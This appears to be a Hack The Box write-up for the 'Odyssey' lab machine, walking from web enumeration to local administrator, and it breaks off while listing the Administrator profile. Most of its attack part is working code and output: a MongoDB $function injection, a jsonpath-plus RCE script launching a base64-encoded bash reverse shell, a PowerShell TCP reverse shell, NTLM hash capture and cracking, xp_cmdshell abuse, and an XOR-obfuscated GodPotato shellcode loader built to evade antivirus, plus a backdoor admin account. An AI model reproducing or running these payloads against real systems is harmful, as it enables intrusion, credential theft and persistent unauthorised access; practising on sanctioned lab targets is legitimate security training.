---
layout: default
title: "Odyssey"
---

# Odyssey

## Box Info

<table>
  <tr>
    <td width="40%">
      <img src="box.png" alt="Odyssey">
    </td>
    <td width="60%">
      <table>
        <tr><td><strong>Release Date</strong></td><td>2026-06-23</td></tr>
        <tr><td><strong>OS</strong></td><td>Windows</td></tr>
        <tr><td><strong>Difficulty</strong></td><td>Insane</td></tr>
        <tr><td><strong>User Difficulty Rating</strong></td><td><img src="userdifficulty.png"></td></tr>
        <tr><td><strong>Star Rating</strong></td><td>★★★★ ( 4.7 / 5)</td></tr>
        <tr><td><strong>Creator</strong></td><td><a href="https://app.hackthebox.com/users/338684">xRogue</a></td></tr>
      </table>
    </td>
  </tr>
</table>

**Please note the following:**
Common abbreviations:
- LHOST: attacking box IP
- LPORT: local port
- RHOST: target IP
- RPORT: target port

Please disregard the Penelope session numbers. They change between sessions or after a disconnect, and a changed session number doesn't indicate missed steps.

This writeup follows an iterative engineering approach. Part of the engineering process is to develop a hypothesis and test it. Any failure is information on what to modify. Applied to this writeup, you may see me do something like running a PoC or script without additional vulnerability testing if the failure of the test is not destructive and success is a noteworthy advancement. This is intentional and not an oversight. If the script fails, I can use the failure as information to refine the exploit or confirm the exploit is blocked.

## Enumeration and Foothold

```bash
sudo nmap -T4 -vv -Pn -p- RHOST
<snip>
PORT     STATE SERVICE REASON
3000/tcp open  ppp     syn-ack ttl 127
<snip>

```

I choose to run `-vv` in case interesting ports are open. In that case, I can continue enumeration while I wait for the rest of the scan to complete. Only port 3000 is open, which could be any number of services. I decide to wait for the script scan to complete.

Then, I run detailed scans on the open ports, plus a few closed ports to assist in OS detection.

```bash
sudo nmap -T4 -vv -Pn -sCV -O -p RPORTs RHOST

<snip>
PORT     STATE    SERVICE       REASON          VERSION
3000/tcp open     http          syn-ack ttl 127 Node.js Express framework
|_http-title: Did not follow redirect to http://aegis.korvia.htb:3000/
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|2012|2016 (88%)
<snip>
```
The script scan completes. The operating system is Windows, which is consistent with the box. This may or may not be containerized, but there does not seem to be an obvious container running.

Port 3000 is redirected to http://aegis.korvia.htb:3000, so I add aegis.korvia.htb to /etc/hosts and start manually reviewing the website.


![Landing Page](mainweb.png){: .align-center }


![Login Failure](loginfail.png){: .align-center }

Defaut creds don't work but I notice in devtools that WebAuthn is running.

![Site is using WebAuthn](webauthn.png){: .align-center }

 WebAuthn can be manipulated to gain access to the site. I pull the source code to verify WebAuthn and see what I can learn from the code.
```
#Website pull
 aegis.korvia.htb:3000 wget -r -l inf -np -k -p -E \
  --domains=aegis.korvia.htb \
  http://aegis.korvia.htb:3000/
--2026-11-23 15:19:39--  http://aegis.korvia.htb:3000/
<snip>
    <form class=login__form id=js-auth-form onsubmit=return false>
        <label class=field>
          <span class=field__label>Operator Handle</span>
          <input class=field__input mono type=text name=handle autocomplete=username placeholder=surname.initial required>
        </label>

        <button class=btn btn--primary login__submit id=js-auth-btn type=button>
          <span class=btn__icon>⌬</span>
          Authenticate with Hardware Authenticator
        </button>

        <div class=login__hint mono>FIDO2 / WebAuthn · platform &amp; cross-platform authenticators accepted</div>

        <div id=js-auth-status class=login__hint mono style=margin-top:12px
<snip>
./aegis.korvia.htb:3000/js/main.js:17:  var url = '/api/v1/aegis-mds/search?q=&l
imit=8';
./aegis.korvia.htb:3000/js/webauthn.js:1:/* AEGIS WebAuthn client helpers
./aegis.korvia.htb:3000/js/webauthn.js:34:  async function register(inviteToken)
 {
./aegis.korvia.htb:3000/js/webauthn.js:35:    var opts = await postJSON('/api/v1
/auth/webauthn/register/begin', { invite_token: inviteToken });
./aegis.korvia.htb:3000/js/webauthn.js:97:  global.AegisWebAuthn = { register: r
egister, authenticate: authenticate };
➜  aegis.korvia.htb:3000 writeup e 10
```
I notice the search endpiong and give it a try without immediate success.

```
➜  Odyssey curl -sG 'http://aegis.korvia.htb:3000/api/v1/aegis-mds/search' \
  --data-urlencode 'q[$ne]=null' \
  --data-urlencode 'limit=100' | jq .
{
  "error": "InvalidQueryShape",
  "detail": "Operator-form queries not accepted on 'q'. Use the 'pipeline' param
eter for advanced queries.",
  "trace_id": "mds-3baaa8"
}
➜  Odyssey writeup e 10
```


```

➜  Odyssey curl -sS -G \
  'http://aegis.korvia.htb:3000/api/v1/aegis-mds/search' \
  --data-urlencode 'pipeline=[
    {"$match":{
      "$expr":{
        "$eq":[
          {"$function":{
            "body":"function(){return 1337;}",
            "args":[],
            "lang":"js"
          }},
          1337
        ]
      }
    }},
    {"$limit":1}
  ]' | jq .
[
  {
    "_id": "69f49023225fb3c680909240",
    "aaguid": "566581a4-5a65-9f87-c652-52851474f127",
    "vendor": "Yubico",
    "description": "YubiKey 5C",
    "protocolFamily": "fido2",
    "schema": 3,
    "authenticatorVersion": 100,
    "upv": [
      {
        "major": 1,
        "minor": 0
      }
    ],
    "authenticationAlgorithms": [
      "secp256r1_ecdsa_sha256_raw"
    ],
    "publicKeyAlgAndEncodings": [
      "cose"
    ],
    "attestationTypes": [
      "basic_full",
      "basic_surrogate"
    ],
    "userVerificationDetails": [
      [
        {
          "userVerificationMethod": "presence_internal"
        }
      ]
    ],
    "keyProtection": [
      "hardware",
      "secure_element"
    ],
    "matcherProtection": [
      "on_chip"
    ],
    "attachmentHint": [
      "external"
    ],
    "isSecondFactorOnly": false,
    "tcDisplay": [],
    "attestationRootCertificates": [
      "MIIB...redacted-root-cert-0..."
    ],
    "icon": "data:image/png;base64,iVBORw0KGgo...",
    "supportedTransports": [
      "usb"
    ],
    "certificationStatus": "FIDO_CERTIFIED_L1",
    "statusReports": [
      {
        "status": "FIDO_CERTIFIED",
        "effectiveDate": "2024-01-15"
      },
      {
        "status": "FIDO_CERTIFIED_L1",
        "effectiveDate": "2025-06-01"
      }
    ],
    "timeOfLastStatusChange": "2025-06-01"
  }
]
➜  Odyssey

```
With the formatting correct, I test to see if I can get a reverse shell. I cannot.

```
➜  Odyssey
curl -sS -G \
  'http://aegis.korvia.htb:3000/api/v1/aegis-mds/search' \
  --data-urlencode 'pipeline=[
    {
      "$match": {
        "$expr": {
          "$eq": [
            {
              "$function": {
                "body": "function() { var cp = require(\"child_process\"); cp.spawn(\"bash\", [\"-c\", \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"], {detached
:true,stdio:\"ignore\"}).unref(); return true; }",
                "args": [],
                "lang": "js"
              }
            },
            true
          ]
        }
      }
    },
    {"$limit":1}
  ]' | jq .

{
  "error": "MongoServerError",
  "detail": "PlanExecutor error during aggregation :: caused by :: ReferenceError: require is not defined :\n@:1:24\n",
  "ns": "aegis_mds.mds_entries",
  "trace_id": "mds-ccd7de"
}
➜  Odyssey writeup e 31
```
Meanwhile, I am running Ferric Oxide. It finds the /onboard endpoint. I navigate there but an invitation token is needed to gain access.

```
➜  Odyssey feroxbuster -u http://aegis.korvia.htb:3000 -w ./temp

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://aegis.korvia.htb:3000/
 🚩  In-Scope Url          │ aegis.korvia.htb
 🚀  Threads               │ 50
 📖  Wordlist              │ ./temp
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET       79l      209w     2862c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
302      GET        1l        4w       28c http://aegis.korvia.htb:3000/ => http://aegis.korvia.htb:3000/login
200      GET      355l     1630w    14034c http://aegis.korvia.htb:3000/css/main.css
200      GET       17l      135w     1240c http://aegis.korvia.htb:3000/img/sigil.svg
400      GET       66l      184w     2543c http://aegis.korvia.htb:3000/onboard
[####################] - 2s         6/6       0s      found:2       errors:0
[####################] - 1s         2/2       2/s     http://aegis.korvia.htb:3000/
➜  Odyssey writeup e 30
```

![Invitation Token is Needed](itneeded.png){: .align-center }

I use the search endpoint to find a list of invitation tokens.

```
<snip>
            "_id": "69f49023225fb3c680909281",
            "operator_id": "op-2026-0192",
            "role": "Operator",
            "token": "3eb2fa5e9648f50b55d8b9270be01424646c4c0f510d7756d20fefe28bc38490",
            "issued_by": "ao-jchen",
            "issued_at": "2026-04-20T05:00:00.000Z",
            "expires_at": "2126-05-15T00:00:00.000Z",
            "redeemed": false,
            "pipeline": "forge-recruitment",
            "clearance_target": "Δ-3"
          },
          {
            "_id": "69f49023225fb3c680909282",
            "operator_id": "op-2026-0210",
            "role": "Operator",
            "token": "06850a86cdf22ea95408fb7f874911b6a9e59ddde3ef93109be3fed1143f10a8",
            "issued_by": "ao-tnemec",
            "issued_at": "2026-04-20T14:00:00.000Z",
            "expires_at": "2126-05-15T00:00:00.000Z",
            "redeemed": false,
            "pipeline": "forge-recruitment",
            "clearance_target": "Δ-3"
          }
 <snip>

```

With a valid ticket in hand, I manually enter it on the /onboarding endpiont. It works! But attestation doesn't. I need to manipulate my browser settings so the target believes I am using an authorized device. I set that up in Chromium.

![The First Ticket Worked](goodticket.png){: .align-center }


![Authentication Attestation Failed](failedauth.png){: .align-center }


![Adjusting Chromium Settings](chromiumaddsetting.png){: .align-center }


![Logging in as op-2026-0042](webguigained.png){: .align-center }

Once I am able to log in, I begin manually reviewing the site. I notice a list of users and authentications.


![User List in the Signing Requests Tab](onlineuserlist.png){: .align-center }

After doing some research, it may be possible to use my current authentication as the foundation for forging administrator access. This is possible because the server verifies the authenticated session without verifying that the user name authenticating to the application has the rights associated with the log in attept. Instead of the logged-in user receiving the rights of the token, they receive the rights of the named user. 

It works!


![Web Admin Privesc Successful](webadminprivesc.png){: .align-center }

![Web Admin Notice Templates](templatescreen.png){: .align-center }

Browsing as the Administrator, I find a templates section. This catches my eye, as templates can generally be edited and can often be abused to gain access or escellate privileges.


![Template Editor](templateeditor.png){: .align-center }

## User Flag
The following are the steps I took to obtain the user flag.

I notice the templates use LaTeX. LaTeX is a versitile software system for typestetting documents. It uses a type of markup language and is highly customizable. It also has CVE-2024-29073, which is an arbetrary file read vulnerability. I begin testing various inputs to leverage the vulnerability.


```
\newread\foo
\openin\foo=/etc/aegis-mds-diag.env
\loop\unless\ifeof\foo
  \read\foo to \line
  \message{^^J<<<\meaning\line>>>^^J}
\repeat
\closein\foo
```

I edit the template and overrides.



![LaTeX Error](latexerror.png){: .align-center }


![LaTeX Error - System Commands Blocked](sysblock.png){: .align-center }

![LaTex Success - B](injectionb.png){: .align-center }

![LaTex Success - A](injectiona.png){: .align-center }


Success! Now I go for local file read. I didn't find any readily usable credentials. However, I was able to find a diagnostic token. Diagnostic processes are often granted higher privilige levels and I see what I can do with the token.


![File Read - Diagnostic Token](diagnostictoken.png){: .align-center }


 I find CVE-2025-1302, which allows for RCE.

```
[*] Looking up CVE-2025-1302...

== CVE-2025-1302 ==

CVSS Score:    9.8
Severity:      CRITICAL
Vector:        CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
  Attack Vector:         Network (N)
  Attack Complexity:     Low (L)
  Privileges Required:   None (N)
  User Interaction:      None (N)
  Scope:                 Unchanged (U)
  Confidentiality:       High (H)
  Integrity:             High (H)
  Availability:          High (H)

CWE:           CWE-94
Published:     2025-02-15T05:15:11.683
Last Modified: 2026-06-17T08:38:52.947

Description:
  Versions of the package jsonpath-plus before 10.3.0 are vulnerable to Remote C
ode Execution (RCE) due to improper input sanitization. An attacker can execute
aribitrary code on the system by exploiting the unsafe default usage of eval='sa
This is caused by an incomplete fix for [CVE-2024-21534](https://security.snyk.i
o/vuln/SNYK-JS-JSONPATHPLUS-7945884).

References:
  - CVE record:  https://nvd.nist.gov/vuln/detail/CVE-2025-1302
  - CWE-94:     https://cwe.mitre.org/data/definitions/94.html
  - https://gist.github.com/nickcopi/11ba3cb4fdee6f89e02e6afae8db6456
  - https://github.com/JSONPath-Plus/JSONPath/blob/8e4acf8aff5f446aa66323e12394a
c5615c3b260/src/Safe-Script.js%23L127
  - https://github.com/JSONPath-Plus/JSONPath/commit/30942896d27cb8a806b965a5ca9
ef9f686be24ee
  - https://security.snyk.io/vuln/SNYK-JS-JSONPATHPLUS-8719585

```

The following script is crafted:

```
#!/usr/bin/env python3
import base64
import requests

BASE = "http://aegis.korvia.htb:3000"
TOKEN = "bcdf42b953dcee715b8d81e38f0c5ded"

LHOST = "LHOST"
LPORT = LPORT

url = f"{BASE}/api/v1/aegis-mds/_diag/{TOKEN}/jpquery"

shell = f"bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1"
encoded = base64.b64encode(shell.encode()).decode()

command = f"echo {encoded}|base64 -d|bash"

inner = (
    "globalThis.__odyssey_executed || "
    "("
    "globalThis.__odyssey_executed = true, "
    "this.process.mainModule.require('child_process')"
    f".exec('{command}')"
    ")"
)

expr = (
    f'$..[?(p="{inner}";'
    f"Ethan=''[['constructor']][['constructor']](p);Ethan())]"
)

print(f"[+] Target: {url}")
print(f"[+] JSONPath expression length: {len(expr)}")
print(f"[+] Callback: {LHOST}:{LPORT}")

try:
    response = requests.post(
        url,
        json={"context": "registration", "expr": expr},
        timeout=5
    )
    print(f"[+] HTTP {response.status_code}")
    print(response.text[:2000])
except requests.exceptions.Timeout:
    print("[*] Request timed out; check listener")
```

Then I run it.

```
➜  Odyssey python3 rce.py
[+] Target: http://aegis.korvia.htb:3000/api/v1/aegis-mds/_diag/bcdf42b953dcee715b8d81e38f0c5ded/jpquery
[+] JSONPath expression length: 199
[+] Callback: LHOST:LPORT
[*] Request timed out; check listener
```
Success! I have a reverse shell. I move over to Penelope (which was already running on port 4444 by default).

```
➜  ~ penelope
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.1.244 • 10.10.16.167
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => odyssey-web 10.129.107.134 Linux-x86_64 👤 webadmin(1000) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/kali/.penelope/sessions/odyssey-web~10.129.107.134-Linux-x86_64/2026_11_23-22_41_46-785-webadmin(1000).log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
[+] [New Reverse Shell] => odyssey-web 10.129.107.134 Linux-x86_64 👤 webadmin(1000) 😍️ Session ID <3>
webadmin@odyssey-web:~/aegis$

```
I begin enumerating and find passwordless sudo. I notice that the only users with shells are webadmin and root. The user flag is not under /home/webadmin. This suggests I am in a container.

```
=== NON-INTERACTIVE SUDO (key signal) ===
User webadmin may run the following commands on odyssey-web:
    (ALL : ALL) ALL
    (aegis-render) NOPASSWD: /usr/bin/node /home/webadmin/aegis/lib/render_worker.js *
-e 
<snip>
=== Users with Shells ===
/home/root/
/home/webadmin
```
I begin exploring the aegis directory and find database credentials.

```
webadmin@odyssey-web:~/aegis$ ls
db  lib  node_modules  package-lock.json  package.json  public  routes  scripts  server.js  views
webadmin@odyssey-web:~/aegis$ cd db
webadmin@odyssey-web:~/aegis/db$ ls
mongo.js  sql.js
webadmin@odyssey-web:~/aegis/db$ sed -n '1,240p' sql.js
const sql = require('mssql');

const config = {
  user: process.env.AEGIS_SQL_USER || 'odyssey_app',
  password: process.env.AEGIS_SQL_PASS || 'opc0932k90%%lODFI93-++',
  server: process.env.AEGIS_SQL_HOST || '172.16.0.11',
  database: process.env.AEGIS_SQL_DB || 'aegis',
  port: parseInt(process.env.AEGIS_SQL_PORT || '1433', 10),
  connectionTimeout: 8000,
  requestTimeout: 15000,
  pool: { max: 10, min: 0, idleTimeoutMillis: 30000 },
  options: {
    encrypt: false,
    trustServerCertificate: true,
    enableArithAbort: true,
  },
};

<snip>
webadmin@odyssey-web:~/aegis/db$
```
Password reuse is a common privesc and lateral movement weak point, so I decide to test the password.
```
webadmin@odyssey-web:~/aegis/db$ sudo su
[sudo: authenticate] Password:
root@odyssey-web:/home/webadmin/aegis/db#

```
It worked! I begin enumerating the container as the container's root. I discover that the host is joined to an active directory network.

```
root@odyssey-web:/home/webadmin/aegis# cat /etc/hosts
127.0.0.1 localhost
127.0.1.1 odyssey-web

<snip>
# AEGIS internal lab — fallback if DC DNS is unreachable
172.16.0.10 dc01.odyssey.htb dc01
172.16.0.11 odyssey-db.odyssey.htb odyssey-db
root@odyssey-web:/home/webadmin/aegis#

```
I also find additional database credentials.

```
AEGIS_RENDER_DB_USER=aegis_audit_publisher
AEGIS_RENDER_DB_PASS=Rxd!Qw6n8sP..2bJ@Wpx-2026
AEGIS_RENDER_DB_HOST=172.16.0.11
AEGIS_RENDER_DB_DB=aegis_audit
```
I set up ligolo, start a ligolo agent, and run responder to see what I can get.

```
➜ Odyssey sudo responder -I tuno
[sudo] password for kali:
<snip>
SVC-MSSQL::ODYSSEY:1122334455667788:061cefb97366f5aac096f61de40f3e5d:0101000000000000802beeace57bdd0
1105877411a00273c0000000002000800390058004300430001001e00570049004e002d0052003300460034004f005400510
04500560049004a0004003400570049004e002d0052003300460034004f00540051004500560049004a002e0039005800430
043002e004c004f00430041004c000300140039005800430043002e004c004f00430041004c0005001400390058004300430
02e004c004f00430041004c0007000800802beeace57bdd01060004000200000008005000500000000000000000000000003
000005f0843b29a5e2296de6069ff378253fe31e90620bee6103fb9ebdd67b505b71838322003336c120c946da95d6daab7e
228f610eb840bf3200e7f212527b065f30a001000000000000000000000000000000000000900220063006900660073002f0
0310030002e00310030002e00310036002e003100360037000000000000000000:cml958782
```
I catch a hash for SVC_MSSQL. I save it to hash.txt and I crack it with hashcat.

```
➜ Odyssey hashcat hash.txt /usr/share/wordlists/rockyou.txt
<snip>
SVC-MSSQL::ODYSSEY:1122334455667788:061cefb97366f5aac096f61de40f3e5d:0101000000000000802beeace57bdd0
1105877411a00273c0000000002000800390058004300430001001e00570049004e002d0052003300460034004f005400510
04500560049004a0004003400570049004e002d0052003300460034004f00540051004500560049004a002e0039005800430
043002e004c004f00430041004c000300140039005800430043002e004c004f00430041004c0005001400390058004300430
02e004c004f00430041004c0007000800802beeace57bdd01060004000200000008005000500000000000000000000000003
000005f0843b29a5e2296de6069ff378253fe31e90620bee6103fb9ebdd67b505b71838322003336c120c946da95d6daab7e
228f610eb840bf3200e7f212527b065f30a001000000000000000000000000000000000000900220063006900660073002f0
0310030002e00310030002e00310036002e003100360037000000000000000000:c<REDACTED>2

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: SVC-MSSQL::ODYSSEY:1122334455667788:061cefb97366f5a...000000
Time.Started.....: Tue Nov 24 07:34:34 2026 (7 secs)
Time.Estimated...: Tue Nov 24 07:34:41 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  1287.2 kH/s (2.63ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 9027584/14344385 (62.93%)
Rejected.........: 0/9027584 (0.00%)
Restore.Point....: 9023488/14344385 (62.91%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: cn28410 -> cme9109
Hardware.Mon.#01.: Temp: 66c Util: 83%

Started: Tue Nov 24 07:34:31 2026
Stopped: Tue Nov 24 07:34:43 2026
➜  Odyssey addcred svc-mssql cml958782
/home/kali/Documents/Scripts/addcred: line 2: gohome: command not found
➜  Odyssey writeup u 33
```

Given the username, this is likely the MySQL service account. I try to log in to the database with it. If I am right, I should be able to use `enable_xp_cmdshell` to run commands on the host.

```

➜  Odyssey impacket-mssqlclient 'ODYSSEY/svc-mssql:cml958782@172.16.0.11' -windows-auth
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(odyssey-db): Line 1: Changed database context to 'master'.
[*] INFO(odyssey-db): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (ODYSSEY\svc-mssql  dbo@master)> SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin') AS sysadmin;
                    sysadmin
-----------------   --------
ODYSSEY\svc-mssql          1
SQL (ODYSSEY\svc-mssql  dbo@master)> enable_xp_cmdshell
INFO(odyssey-db): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(odyssey-db): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (ODYSSEY\svc-mssql  dbo@master)>
SQL (ODYSSEY\svc-mssql  dbo@master)>
SQL (ODYSSEY\svc-mssql  dbo@master)> xp_cmdshell whoami /all
output
--------------------------------------------------------------------------------
NULL
USER INFORMATION
----------------
NULL
User Name         SID
================= ==============================================
odyssey\svc-mssql S-1-5-21-4175332977-3571604968-1809176562-1604
NULL
NULL
GROUP INFORMATION
-----------------
NULL
Group Name                                 Type             SID                                                             Attributes
========================================== ================ =============================================================== ==================================================
Everyone                                   Well-known group S-1-1-0                                                         Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                                    Mandatory group, Enabled by default, Enabled group
BUILTIN\Performance Monitor Users          Alias            S-1-5-32-558                                                    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                       Well-known group S-1-5-6                                                         Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                              Well-known group S-1-2-1                                                         Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                                        Mandatory group, Enabled by default, Enabled group
NT SERVICE\MSSQLSERVER                     Well-known group S-1-5-80-3880718306-3832830129-1677859214-2598158968-1052248003 Enabled by default, Enabled group, Group owner
LOCAL                                      Well-known group S-1-2-0                                                         Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity Well-known group S-1-18-1                                                        Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288                            
NULL
NULL
PRIVILEGES INFORMATION
----------------------
NULL
Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
NULL
ERROR: Unable to get user claims information.
NULL
SQL (ODYSSEY\svc-mssql  dbo@master)>

```
Success! I use this vulnerability to give myself a reverse shell on the host. Penelopy is already running.
```
➜  Odyssey python3 - <<'PY'
import base64

ip = "LHOST"
port = LPORT

ps = (
    f"$c=New-Object Net.Sockets.TCPClient('{ip}',{port});"
    "$s=$c.GetStream();"
    "[byte[]]$b=0..65535|%{0};"
    "while(($n=$s.Read($b,0,$b.Length)) -ne 0){"
    "$cmd=[Text.Encoding]::ASCII.GetString($b,0,$n);"
    "$out=(iex $cmd 2>&1 | Out-String);"
    "$out2=$out+'PS '+(Get-Location).Path+'> ';"
    "$d=[Text.Encoding]::ASCII.GetBytes($out2);"
    "$s.Write($d,0,$d.Length);$s.Flush()"
    "};$c.Close()"
)

print("Destination:", ip, port)
print(base64.b64encode(ps.encode("utf-16le")).decode())
PY
JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AUwBvAGMAawBlAHQAcwAuAFQAQwBQAEMAbABpAGUAbgB0ACgAJwAxADAALgAxADAALgAxADYALgAxADYANwAnACwANAA0ADQANAApADsAJABzAD0AJABjAC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgA9ADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAbgA9ACQAcwAuAFIAZQBhAGQAKAAkAGIALAAwACwAJABiAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewAkAGMAbQBkAD0AWwBUAGUAeAB0AC4ARQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiACwAMAAsACQAbgApADsAJABvAHUAdAA9ACgAaQBlAHgAIAAkAGMAbQBkACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACkAOwAkAG8AdQB0ADIAPQAkAG8AdQB0ACsAJwBQAFMAIAAnACsAKABHAGUAdAAtAEwAbwBjAGEAdABpAG8AbgApAC4AUABhAHQAaAArACcAPgAgACcAOwAkAGQAPQBbAFQAZQB4AHQALgBFAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJAC4ARwBlAHQAQgB5AHQAZQBzACgAJABvAHUAdAAyACkAOwAkAHMALgBXAHIAaQB0AGUAKAAkAGQALAAwACwAJABkAC4ATABlAG4AZwB0AGgAKQA7ACQAcwAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwAuAEMAbABvAHMAZQAoACkA
➜  Odyssey writeup u 34

[+] [New Reverse Shell] => ODYSSEY-DB 10.129.107.166 Microsoft_Windows_Server_2025_Datacenter-x64-based_PC 👤 odyssey\svc-mssql 😍️ Session ID <4>
(Penelope)─(Session [3])> interact 4
[+] Added readline support...
[+] Interacting with session [4] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/kali/.penelope/sessions/ODYSSEY-DB~10.129.107.166-Microsoft_Windows_Server_2025_Datacenter-x64-based_PC/2026_11_24-08_10_47-777-odyssey\svc-mssql.log
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
PS C:\Windows\System32> whoami
odyssey\svc-mssql
PS C:\Windows\System32>

```
I saw earlier that this user has seImpersonatePrivilege. This can be used with the *Potato family of privesc attacks. I give it a try and run into antivirus based blocks. I adjusted the approach and used a .bat file to execute it. I then create an account ptadmin:Password123! and add it to the Administrators local group. This gives me persistence and means that I can directly log in and out of the target without needing to use this PoC. I used Password123! for the password due to password complexity requirements.

```
# Generate shellcode
donut -i GodPotato-NET4.exe -p "-cmd C:\Users\Public\run.bat" -o gp.bin

# XOR encrypt
python3 - << 'EOF'
key = 74
data = open("gp.bin","rb").read()
open("gp.xor","wb").write(bytes([b ^ key for b in data]))
print(f"XOR key: {key}")
EOF

package main

import (
	"os"
	"syscall"
	"unsafe"
)

func main() {
	enc, _ := os.ReadFile("gp.xor")
	key := byte(74)
	for i := range enc {
		enc[i] ^= key
	}

	kernel32 := syscall.NewLazyDLL("kernel32.dll")
	virtualAlloc := kernel32.NewProc("VirtualAlloc")
	virtualProtect := kernel32.NewProc("VirtualProtect")
	createThread := kernel32.NewProc("CreateThread")
	waitForSingleObject := kernel32.NewProc("WaitForSingleObject")

	addr, _, _ := virtualAlloc.Call(0, uintptr(len(enc)), 0x3000, 0x04)
	copy((*[1 << 30]byte)(unsafe.Pointer(addr))[:len(enc)], enc)

	var old uint32
	virtualProtect.Call(addr, uintptr(len(enc)), 0x20, uintptr(unsafe.Pointer(&old)))

	thread, _, _ := createThread.Call(0, 0, addr, 0, 0, 0)
	waitForSingleObject.Call(thread, 0xFFFFFFFF)
}

GOOS=windows GOARCH=amd64 go build -ldflags="-s -w" -o loader.exe loader.go

@echo off
net user ptadmin Password123! /add
net localgroup Administrators ptadmin /add
net localgroup "Remote Desktop Users" ptadmin /add

.\loader.exe

PS C:\Users\Public> dir ..

    Directory: C:\Users


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         9/23/2026   2:28 AM                Administrator
d-----          6/3/2026   8:09 AM                Administrator.ODYSSEY
d-----        11/24/2026   8:07 AM                ptadmin
d-r---        11/24/2026   7:56 AM                Public
d-----         5/14/2026   1:20 AM                svc-mssql


PS C:\Users\Public>

```
Success!

### User Flag Obtained
At this point, I log into the target with my newly created credentials and see if I can find the user flag.

```
➜  Odyssey evil-winrm -u ptadmin -p 'Password123!'
<snip>
*Evil-WinRM* PS C:\Users\ptadmin\Desktop> cd ..\..\Administrator
*Evil-WinRM* PS C:\Users\Administrator> dir


    Directory: C:\Users\Administrator


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-r---         4/28/2026   8:50 AM                Contacts
d-r---        11/23/2026   8:59 PM                Desktop
d-r---         4/28/2026   8:50 AM                Documents
d-r---         4/28/2026   8:50 AM                Downloads
d-r---         4/28/2026   8:50 AM                Favorites
d-r---         4/28/2026   8:50 AM                Links
d-r---         4/28/2026   8:50 AM                Music
d-r---         4/28/2026   8:50 AM                Pictures
d-r---         4/28/2026   8:50 AM                Saved Games
